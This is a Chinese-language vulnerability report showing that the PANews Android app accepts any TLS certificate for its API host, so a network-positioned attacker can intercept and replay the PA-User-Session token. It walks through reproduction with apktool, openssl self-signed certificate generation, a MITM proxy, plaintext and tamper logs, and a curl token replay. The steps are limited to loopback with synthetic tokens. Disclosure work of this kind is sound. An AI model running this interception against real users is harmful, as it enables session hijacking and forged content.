# PANews Android v3.0.23 空 X509TrustManager → universal-api 会话可被透明中间人截获

> 类别：info-leak / 传输层信任配置缺陷（客户端侧）
> 严重度：high，**前置=网络位置，非远程**
> 适用面：任何 APK 内 smali 出现「空 checkServerTrusted + 无 CertificatePinner」的 OkHttp 客户端

## 一、结论与判据

客户端对 `https://universal-api.panewslab.com` 的证书链不做任何校验。持有「SAN=universal-api.panewslab.com」的**自签**证书的网络位置者，可透明终止 TLS，读到并以明文形式拿到全部 API 请求/响应，其中 `PA-User-Session` 头就是该 API 唯一鉴权凭据（来源是 MMKV 明文 `jwtToken`），可重放接管会话；响应亦可任意篡改（内容伪造 / 钓鱼）。

三步判据，缺一不可：
1. 等价客户端在 SAN 匹配的自签证书下 **握手成功**（TLS1.3）；
2. MITM 侧日志出现 **会话头明文**；
3. 阴性对照（默认 TrustManager，同一端点）**必须失败**。

## 二、根因（静态定位）

- `classes3.dex` → `Lcom/zobo/base_lib/base/a;->invoke()` case 9：
  `SSLContext.getInstance("TLS")` + `TrustManager[]{ new Lv3/c() }` + `ctx.init(null, tm, null)` + `ctx.getSocketFactory()`，随后 `OkHttpClient$Builder().addInterceptor(Lt2/c).sslSocketFactory(sf, tm).build()`。
- `Lv3/c`：`checkServerTrusted(){ }`（空）、`getAcceptedIssuers(){ return new X509Certificate[0]; }`。
- `Lt2/c.intercept()`：`addHeader("PA-User-Session", CacheUtil.getToken())`，token 取自 MMKV `files/mmkv/app` 的明文 `jwtToken`。
- 全 dex 无 `CertificatePinner`、无 `hostnameVerifier(...)`：OkHttp 默认仍设 `endpointIdentificationAlgorithm=HTTPS`，即**主机名校验仍在，只是证书链不校验**——验证者只需自签一张 SAN 匹配的证书。

## 三、复现步骤

### 0) 静态定性
```bash
apktool d app.apk -o out
grep -rn "X509TrustManager" out/smali*/ | head
grep -rn "CertificatePinner\|hostnameVerifier" out/ | head      # 期望无输出
grep -rn "addHeader(\"PA-User-Session\"" out/                   # 泄露物 = 会话头
```

### 1) 生成中间人证书（自签即可，无需 CA 信任）
```bash
openssl req -x509 -newkey rsa:2048 -nodes -days 30 \
  -keyout a.key -out a.crt \
  -subj "/CN=universal-api.panewslab.com" \
  -addext "subjectAltName=DNS:universal-api.panewslab.com"
```

### 2) 起转发型 MITM（只绑回环，**只记录、不对真实用户生效**）
- `127.0.0.1:18181`：处理 `HTTP CONNECT`，用 `a.crt` 终止 TLS；上游用系统 CA 正常校验连真实 `universal-api.panewslab.com:443`，双向转发并记录明文请求/响应；`TAMPER=1` 时改 body 并同步修正 `Content-Length`。
- 等价客户端只向 127.0.0.1 发流量，无真实用户参与。

### 3) 等价客户端（Java/OkHttp 复刻 APK 行为）
复刻三件事：空 `X509TrustManager`；`endpointIdentificationAlgorithm=HTTPS`；拦截器注入 `PA-User-Session`。
```bash
java -Dproxy.port=18181 TrustAllRepro.java proxy-trustall PA-REPRO-11001-TA1
```

### 4) 四模式判据矩阵（实测输出）

| 模式 | 客户端 | 端点 / 证书 | 期望 |
|---|---|---|---|
| proxy-trustall | 空 TM | CONNECT 18181，证书 A SAN=API_HOST | `[CONNECT] 200` + `[HANDSHAKE-OK] TLSv1.3 TLS_AES_256_GCM_SHA384 peerSubject=CN=universal-api.panewslab.com` + `[HTTP] 200` |
| proxy-default（阴性对照） | 默认 TM | 同上 | `[HANDSHAKE-FAIL] SSLHandshakeException: SunCertPathBuilderException: unable to find valid certification path to requested target` |
| direct-trustall | 空 TM | 18444，证书 B SAN=other.example | `[HANDSHAKE-FAIL] CertificateException: No subject alternative DNS name matching universal-api.panewslab.com found.` |
| direct-default + 自签 CA 入 truststore | 默认 TM | 18444，证书 B，链已信任 | 同样 `No subject alternative DNS name matching ...`（证明上一条失败归因是主机名而非链信任） |

### 5) 截获与篡改（同一装置的真实流量透明转发）
```
[MITM] TLS accepted with self-signed cert; negotiated=TLSv1.3 TLS_AES_256_GCM_SHA384
[PLAINTEXT-REQ-BEGIN]
GET /articles?page=1 HTTP/1.1
Host: universal-api.panewslab.com
PA-User-Session: PA-REPRO-11001-TA1
...
[PLAINTEXT-REQ-END]
[UPSTREAM] real TLS ok peer=((('commonName', 'panewslab.com'),),)
[REAL-RESP] HTTP/1.1 200 OK total_bytes=28042
[RELAYED] real upstream response returned to trust-all client verbatim
TAMPER=1 → 客户端收到 "title":"[PWNED-BY-MITM]..."
```

### 6) 截获值的凭据性质
```
curl -H 'PA-User-Session: PA-REPRO-11001-TA1' https://universal-api.panewslab.com/user
→ 401 {"error":true,"status":401,"message":"Session not found"}
```
合成标记必然 401；真实有效 token 会返回用户数据 —— 说明该头即会话凭据、截获值可直接重放。

## 四、常见失败原因（排错顺序）

1. 没有 `HTTP/1.1 200 Connection Established` → 客户端没走 CONNECT（不在代理模式 / MITM 没实现 CONNECT）。
2. `No subject alternative DNS name matching` → **证书 SAN 写错**。空 TrustManager 只跳过证书链，OkHttp 的主机名校验仍生效，别误判为"trust-all 不成立"。
3. 默认 TrustManager 也握手成功 → 你把自签 CA 装进了系统 truststore，归因错误，结论作废。
4. 请求里没有会话头 → 客户端未登录（MMKV 无 token）或拦截器分支未走到；先确认 `CacheUtil.getToken()` 非空。
5. 重放返回 401/403 → 用的合成 token 或 token 已过期；不代表链路不成立。
6. 想拿真实用户 token → **越界**。只用合成标记，只打自控回环端点。

## 五、可利用性边界（为什么不是远程漏洞）

1. 需要**网络位置**：同网段 / 同一 AP / 恶意代理，并能对 `universal-api.panewslab.com` 做 DNS 或 ARP 劫持。
2. 远程化三条闸门均阴性：
   - `universal-api.panewslab.com` 直接解析到 Cloudflare anycast（104.26.3.20 / 104.26.2.20 / 172.67.71.61，无 CNAME），不可被第三方认领；
   - APK 内只引用 `universal-api / image / www` 三个 panewslab 主机，均 CF 代理、无悬挂记录可接管；
   - `http://universal-api...` 301 → https，无明文降级面。
   故不存在"无网络位置也能利用"的 DNS/子域接管路径。
3. 平台侧无法为任意设备制造网络位置；实际风险人群 = 连公共 AP / 被恶意代理/ARP 劫持且已登录的用户。

## 六、影响

- 会话劫持：`PA-User-Session` 明文泄露 → 重放接管账号（读用户资料、写 CMS 等）。
- OTP / 业务数据（用户资料、文章内容）全量对中间人可见。
- 内容伪造：可改 API 返回 JSON（标题/正文），客户端无感展示。
- 二次放大：与 App WebView 侧注入面组合，可在站点源内执行自定义 JS。

## 七、清理

端点仅绑 `127.0.0.1`；测完 `kill` 后 `ss -lntp` 复核无 18181/18444 监听；日志中的 token 一律为合成标记，不落盘真实凭据。